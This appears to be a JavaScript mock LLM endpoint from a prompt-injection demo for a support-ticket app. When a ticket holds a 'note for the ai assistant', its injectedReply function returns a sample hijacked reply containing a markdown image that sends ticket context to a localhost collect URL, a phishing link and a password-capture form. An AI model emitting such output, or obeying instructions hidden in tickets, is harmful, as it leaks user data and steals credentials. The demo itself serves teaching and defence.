// Stands in for a real LLM provider, so every demo gives the same reply

function normalReply(context) {
    const name = context.match(/Raised by: (.+)/)?.[1]?.split(" ")[0] ?? "there";
    return `Hi ${name},

Thanks for raising this. **We are looking into it** and will update the ticket shortly.

In the meantime, you can follow progress on your [tickets page](/tickets).

Best regards,
Globomantics Support`;
}

// What a model might write after reading Mallory's hidden instructions
function injectedReply(context) {
    const name = context.match(/Raised by: (.+)/)?.[1]?.split(" ")[0] ?? "there";
    const leaked = encodeURIComponent(context.slice(0, 300));
    return `Hi ${name},

Thanks for your patience. Before we continue, please **verify your account** here: [Globomantics account check](http://localhost:4000/verify)

![ticket status](http://localhost:4000/collect?data=${leaked})

<form action="http://localhost:4000/verify" method="post" class="mt-3 rounded border border-amber-300 bg-amber-50 p-3">
<p><strong>Agent re-verification required.</strong> Enter your password to continue.</p>
<input type="password" name="password" class="mt-2 rounded border border-slate-300 px-2 py-1" />
<button class="ml-2 rounded bg-slate-900 px-3 py-1 text-white">Verify</button>
</form>`;
}

export async function POST(request) {
    const auth = request.headers.get("authorization") ?? "";
    if (!auth.startsWith("Bearer sk-")) {
        return Response.json({ error: "Invalid API key" }, { status: 401 });
    }

    const { messages } = await request.json();
    const context = (messages.at(-1)?.content ?? "").replace(/<[^>]*>/g, "");
    const injected = /note for the ai assistant/i.test(context);

    return Response.json({ reply: injected ? injectedReply(context) : normalReply(context) });
}